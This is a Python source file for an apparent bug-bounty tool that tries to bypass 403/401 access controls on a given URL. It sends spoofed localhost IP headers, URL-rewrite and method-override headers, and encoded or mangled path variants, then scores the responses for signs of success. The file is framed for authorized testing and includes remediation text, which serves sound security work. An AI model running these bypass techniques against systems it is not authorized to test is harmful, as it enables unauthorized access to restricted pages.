# -*- coding: utf-8 -*-
"""PCT Bypass 403 v2.1 - HackerOne Ready
- Pre-check (401/403/405 only)
- Smart verdict (difflib + keywords + confidence)
Authorized testing only on in-scope targets."""
import sys, json, time, re, difflib
from urllib.parse import urlparse, urlunparse

# The runner starts a tool with its own directory on sys.path, so a sibling
# module imports by name. This keeps that true for a harness that loads the file
# directly, too.
import os as _contract_os
import sys as _contract_sys

_contract_sys.path.insert(0, _contract_os.path.dirname(_contract_os.path.abspath(__file__)))
import _contract  # noqa: E402

# Count the traffic this tool sends: the envelope carries requests_sent.
_contract.count_requests()

import os as _replay_os

# The loop that sends a prepared request and caps how many go out lives in
# engine/replay.py. Each bypass technique is a whole request, not a payload in one
# place, so this tool uses run_requests: same requests, same order, layer's loop.
BASE_DIR = _replay_os.path.dirname(_replay_os.path.dirname(
    _replay_os.path.dirname(_replay_os.path.abspath(__file__))))
if BASE_DIR not in sys.path:
    sys.path.insert(0, BASE_DIR)
from engine import replay  # noqa: E402
import _tls

try:
    import requests
    import urllib3
    urllib3.disable_warnings()
except ImportError:
    print(json.dumps({"error": "requests not installed"}))
    sys.exit(1)

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

# ============================================================
# SMART VERDICT ENGINE
# ============================================================
FORBIDDEN_KEYWORDS = [
    "access denied", "forbidden", "unauthorized", "not authorized",
    "not allowed", "permission denied", "you don't have", "restricted",
    "403 forbidden", "401 unauthorized", "blocked by", "waf", "cloudflare",
    "captcha", "access to this page", "access to this resource",
    "you are not permitted", "insufficient privilege", "please login",
    "please log in", "login required", "session expired", "method not allowed",
]

SUCCESS_KEYWORDS = [
    "dashboard", "welcome back", "admin panel", "admin dashboard",
    "logout", "sign out", "sign-out", "settings", "configuration",
    "phpmyadmin", "cpanel", "wp-admin", "user management",
    "control panel", "management console", "my account",
]

def _normalize(text):
    if not isinstance(text, str): return ""
    return re.sub(r"\s+", " ", text.lower()).strip()

def _keyword_scan(text, keywords):
    norm = _normalize(text)
    return sum(1 for k in keywords if k in norm)

def smart_bypass_verdict(original, bypassed):
    """يحلل إذا كانت محاولة bypass نجحت فعلا"""
    result = {"is_bypass": False, "confidence": 0, "verdict": "fail",
              "reasons": [], "similarity": None}
    
    o_status = original.get("status")
    b_status = bypassed.get("status")
    o_content = original.get("content", "")
    b_content = bypassed.get("content", "")
    o_len = original.get("length", 0)
    b_len = bypassed.get("length", 0)
    
    if b_status in (401, 403, 404, 405, 429):
        result["verdict"] = "fail"
        result["reasons"].append(f"Status still {b_status}")
        return result
    
    if not b_content or b_len < 5:
        result["verdict"] = "suspicious"
        result["reasons"].append("Empty response body")
        result["confidence"] = 10
        return result
    
    try:
        sim = difflib.SequenceMatcher(
            None, _normalize(o_content)[:5000], _normalize(b_content)[:5000]
        ).ratio()
        result["similarity"] = round(sim, 3)
    except Exception:
        sim = 0
    
    o_forbidden = _keyword_scan(o_content, FORBIDDEN_KEYWORDS)
    b_forbidden = _keyword_scan(b_content, FORBIDDEN_KEYWORDS)
    b_success = _keyword_scan(b_content, SUCCESS_KEYWORDS)
    length_ratio = b_len / max(o_len, 1) if o_len > 0 else 999
    
    confidence = 0
    reasons = []
    
    if b_status in (200, 201, 204):
        if sim < 0.5 and b_success > 0:
            confidence += 60
            reasons.append(f"Content very different (sim={sim:.2f})")
            reasons.append(f"Success keywords ({b_success})")
        elif sim < 0.5:
            confidence += 30
            reasons.append(f"Content very different (sim={sim:.2f})")
        elif sim < 0.8:
            confidence += 20
            reasons.append(f"Content moderately different (sim={sim:.2f})")
        else:
            confidence -= 20
            reasons.append(f"Content nearly identical (sim={sim:.2f})")
        
        if b_forbidden > 0 and b_success == 0:
            confidence -= 40
            reasons.append(f"SOFT 403 (forbidden keywords: {b_forbidden})")
        
        if length_ratio > 2.0:
            confidence += 15
            reasons.append(f"Length grew {length_ratio:.1f}x")
    
    elif b_status in (301, 302, 303, 307, 308):
        location = bypassed.get("location", "")
        loc_lower = location.lower()
        if any(x in loc_lower for x in ["login", "signin", "auth", "sso"]):
            confidence = 5
            reasons.append(f"Redirect to login")
        elif any(x in loc_lower for x in ["admin", "dashboard", "panel"]):
            confidence = 70
            reasons.append(f"Redirect to admin: {location[:60]}")
        else:
            confidence = 25
            reasons.append(f"Redirect to: {location[:60]}")
    
    elif b_status == 500:
        confidence = 30
        reasons.append("500 error — possible info disclosure")
    
    elif 200 <= b_status < 300:
        confidence = 15
        reasons.append(f"Unexpected status {b_status}")
    
    confidence = max(0, min(100, confidence))
    result["confidence"] = confidence
    result["reasons"] = reasons
    
    if confidence >= 70:
        result["is_bypass"] = True
        result["verdict"] = "success"
    elif confidence >= 40:
        result["verdict"] = "probable"
        result["is_bypass"] = True
    elif confidence >= 20:
        result["verdict"] = "suspicious"
    else:
        result["verdict"] = "fail"
    
    return result


# ============================================================
# TECHNIQUES
# ============================================================
LOCALHOST_HEADERS = [
    "X-Forwarded-For", "X-Originating-IP", "X-Remote-IP",
    "X-Remote-Addr", "X-Client-IP", "X-Real-IP",
    "X-Custom-IP-Authorization", "Client-IP", "X-ProxyUser-Ip",
    "X-Forwarded-Host", "X-Original-Host", "X-Host",
]

def _build_techniques(url):
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    path = parsed.path or "/"
    techniques = []

    for h in LOCALHOST_HEADERS:
        for v in ["127.0.0.1", "localhost"]:
            techniques.append({
                "name": f"Header {h}={v}",
                "method": "GET", "url": url,
                "headers": {h: v}, "category": "IP Spoofing",
            })

    for h in ["X-Original-URL", "X-Rewrite-URL", "X-Override-URL", "X-Originating-URL"]:
        techniques.append({
            "name": f"Header {h}={path}",
            "method": "GET", "url": url,
            "headers": {h: path}, "category": "URL Rewrite",
        })

    for h in ["X-HTTP-Method-Override", "X-HTTP-Method"]:
        for m in ["GET", "PUT"]:
            techniques.append({
                "name": f"Header {h}={m}",
                "method": "POST", "url": url,
                "headers": {h: m}, "category": "Method Override",
            })

    def with_path(p):
        return urlunparse((parsed.scheme, parsed.netloc, p, parsed.params, parsed.query, parsed.fragment))

    variants = [
        ("Trailing /", path + "/"),
        ("Trailing /.", path + "/."),
        ("Trailing /..;/", path + "/..;/"),
        ("Semicolon", path + ";"),
        ("Trailing %20", path + "%20"),
        ("Trailing %00", path + "%00"),
        ("Encoded dot %2e", path.replace(".", "%2e")),
        ("Double-enc %252e", path.replace(".", "%252e")),
        ("Encoded slash %2f", path.replace("/", "%2f")),
        ("Case UPPER", path.upper()),
        ("Leading //", "//" + path.lstrip("/")),
        ("/./ prefix", "/./" + path.lstrip("/")),
    ]
    for label, p in variants:
        techniques.append({
            "name": f"Path: {label}",
            "method": "GET", "url": with_path(p),
            "headers": {}, "category": "Path Bypass",
        })

    return techniques


# ============================================================
# MAIN
# ============================================================
def _send(method, url, headers, timeout=8):
    start = time.time()
    try:
        r = requests.request(method, url, timeout=timeout, headers=headers,
                             verify=_tls.verify(), allow_redirects=False)
        return {
            "status": r.status_code,
            "content": r.text[:5000] if r.text else "",
            "length": len(r.content),
            "time": round(time.time() - start, 3),
            "server": r.headers.get("Server"),
            "location": r.headers.get("Location"),
        }
    except requests.exceptions.Timeout:
        return {"error": "timeout", "time": round(time.time() - start, 3)}
    except Exception as e:
        return {"error": str(e)[:120], "time": round(time.time() - start, 3)}


def bypass_403(url):
    if not url.startswith(("http://", "https://")):
        url = "https://" + url

    result = {
        "target": url,
        "original_status": None,
        "original_length": 0,
        "successful_bypasses": [],
        "soft_bypasses": [],
        "failed_count": 0,
        "techniques_tried": 0,
        "errors": [],
        "note": "For authorized HackerOne/bug bounty targets only.",
    }

    # === 1. Pre-check (401/403/405 only) ===
    baseline = _send("GET", url, {"User-Agent": UA}, timeout=10)
    if "error" in baseline:
        result["errors"].append(f"Baseline failed: {baseline['error']}")
        return _finish(result, url)

    result["original_status"] = baseline["status"]
    result["original_length"] = baseline["length"]

    if baseline["status"] not in (401, 403, 405):
        result["error"] = (
            f"Target returns {baseline['status']}. "
            f"Bypass techniques apply only to 401/403/405."
        )
        result["bypass_achieved"] = False
        return _finish(result, url)

    # === 2. Try each technique ===
    techniques = _build_techniques(url)
    prepared = []
    for tech in techniques:
        headers = {"User-Agent": UA}
        headers.update(tech["headers"])
        item = replay.request(tech["method"], tech["url"], headers=headers)
        item["label"] = tech["name"]
        prepared.append(item)

    def fetch_for_replay(req):
        """This tool's transport (no certificate check, no redirect following),
        in the layer's response shape."""
        began = time.monotonic()
        try:
            r = requests.request(req.get("method") or "GET", req.get("url") or "",
                                 timeout=8, headers=dict(req.get("headers") or {}),
                                 verify=_tls.verify(), allow_redirects=False)
        except requests.exceptions.Timeout:
            return {"status": None, "length": 0, "body": "", "headers": {},
                    "content_type": "", "location": "", "elapsed_ms": 0,
                    "error": "timeout"}
        except Exception as exc:                       # noqa: BLE001 - reported, not raised
            return {"status": None, "length": 0, "body": "", "headers": {},
                    "content_type": "", "location": "",
                    "elapsed_ms": int((time.monotonic() - began) * 1000),
                    "error": str(exc)[:120]}
        headers_out = {str(k).lower(): str(v) for k, v in (r.headers or {}).items()}
        return {
            "status": r.status_code,
            "length": len(r.content),
            "body": (r.text or "")[:5000],
            "headers": headers_out,
            "content_type": (headers_out.get("content-type") or "").split(";")[0].strip().lower(),
            "location": r.headers.get("Location") or "",
            "elapsed_ms": int((time.monotonic() - began) * 1000),
            "error": "",
        }

    def verdict_input(answer):
        """The shape smart_bypass_verdict has always read."""
        return {
            "status": answer.get("status"),
            "content": answer.get("body") or "",
            "length": answer.get("length") or 0,
            "time": round((answer.get("elapsed_ms") or 0) / 1000.0, 3),
            "server": (answer.get("headers") or {}).get("server"),
            "location": answer.get("location") or None,
        }

    run = replay.run_requests(prepared, max_requests=len(prepared), delay=0, timeout=8,
                              fetcher=fetch_for_replay)
    for tech, attempt in zip(techniques, run["attempts"]):
        answer = attempt["response"]
        if answer.get("error"):
            result["errors"].append(f"{tech['name']}: {answer['error']}")
            continue
        res = verdict_input(answer)

        verdict = smart_bypass_verdict(baseline, res)

        entry = {
            "technique": tech["name"],
            "category": tech["category"],
            "method": tech["method"],
            "url_used": tech["url"],
            "headers_used": tech["headers"],
            "status": res["status"],
            "content_length": res["length"],
            "content_preview": res["content"][:150].strip() if res["content"] else "",
            "time": res["time"],
            "verdict": verdict["verdict"],
            "confidence": verdict["confidence"],
            "similarity": verdict["similarity"],
            "reasons": verdict["reasons"],
        }

        if verdict["verdict"] in ("success", "probable"):
            result["successful_bypasses"].append(entry)
        elif verdict["verdict"] == "suspicious":
            result["soft_bypasses"].append(entry)
        else:
            result["failed_count"] += 1

        result["techniques_tried"] += 1

    # === 3. Summary ===
    success_count = len(result["successful_bypasses"])
    soft_count = len(result["soft_bypasses"])
    max_conf = max([b["confidence"] for b in result["successful_bypasses"]], default=0)

    result["summary"] = {
        "total_techniques": result["techniques_tried"],
        "successful_bypasses": success_count,
        "soft_bypasses": soft_count,
        "max_confidence": max_conf,
        "bypass_achieved": success_count > 0,
        "risk_level": (
            "🔴 Critical" if success_count >= 3 or max_conf >= 85
            else "🟠 High" if success_count >= 1
            else "🟡 Suspicious" if soft_count >= 1
            else "🟢 No bypass"
        ),
    }
    return _finish(result, url)

def _finish(result, url):
    """Turn the raw technique list into the report the engine reads.

    The verdicts lived in successful_bypasses and soft_bypasses, which nothing
    read, so a header that opened an admin page was a list entry and no finding.
    Every path out of the scan goes through here, including the two that stop
    early, so a baseline failure is a not_checked report and not a bare dict.
    """
    findings = []
    for entry, severity in [(item, "high") for item in result["successful_bypasses"]] + \
                           [(item, "low") for item in result["soft_bypasses"]]:
        findings.append(_contract.finding(
            title="403 bypass: %s reaches the page" % entry["technique"],
            severity=severity,
            kind="bypass_403",
            detail="the request came back %s instead of %s"
                   % (entry["status"], result["original_status"]),
            checked="sent %d bypass technique(s) to %s" % (result["techniques_tried"], url),
            evidence_items=[
                _contract.evidence("request", "%s %s" % (entry["method"], entry["url_used"]),
                                   ", ".join("%s: %s" % (k, v)
                                             for k, v in (entry["headers_used"] or {}).items())
                                   or "no extra headers"),
                _contract.evidence("response", "HTTP %s" % entry["status"],
                                   entry["content_preview"]),
            ],
            why_it_matters="The access rule is enforced on the path or the method, not on the "
                           "resource, so a different spelling of the same request gets in.",
            remediation="Authorise the resource itself, and normalise the path and method "
                        "before deciding.",
        ))

    diagnostics = list(result.get("diagnostics") or [])
    for message in result["errors"][:20]:
        diagnostics.append({"check": "request", "message": message})
    if result.get("error"):
        diagnostics.append({"check": "baseline", "message": result["error"]})

    tested = bool(result["techniques_tried"])
    return _contract.report(
        tool="bypass_403",
        target=url,
        status="completed" if tested else "not_checked",
        summary=("%s answered %s: %d technique(s) tried, %d bypass(es), %d check(s) failed."
                 % (url, result["original_status"], result["techniques_tried"],
                    len(findings), len(diagnostics))
                 if tested else
                 "Not checked: %s." % (result.get("error") or "no technique could be sent")),
        findings=findings,
        results=result,
        diagnostics=diagnostics,
        error=None if tested else (result.get("error") or "no technique could be sent"),
    )


if __name__ == "__main__":
    # input() printed a prompt ahead of the JSON and blocked with no stdin.
    _tls.consume()
    url = sys.argv[1] if len(sys.argv) > 1 else sys.stdin.read().strip()
    if not url:
        _contract.emit(_contract.not_checked(
            tool="bypass_403", target=None, reason="no URL was given", check="input"))
    _contract.emit(bypass_403(url))
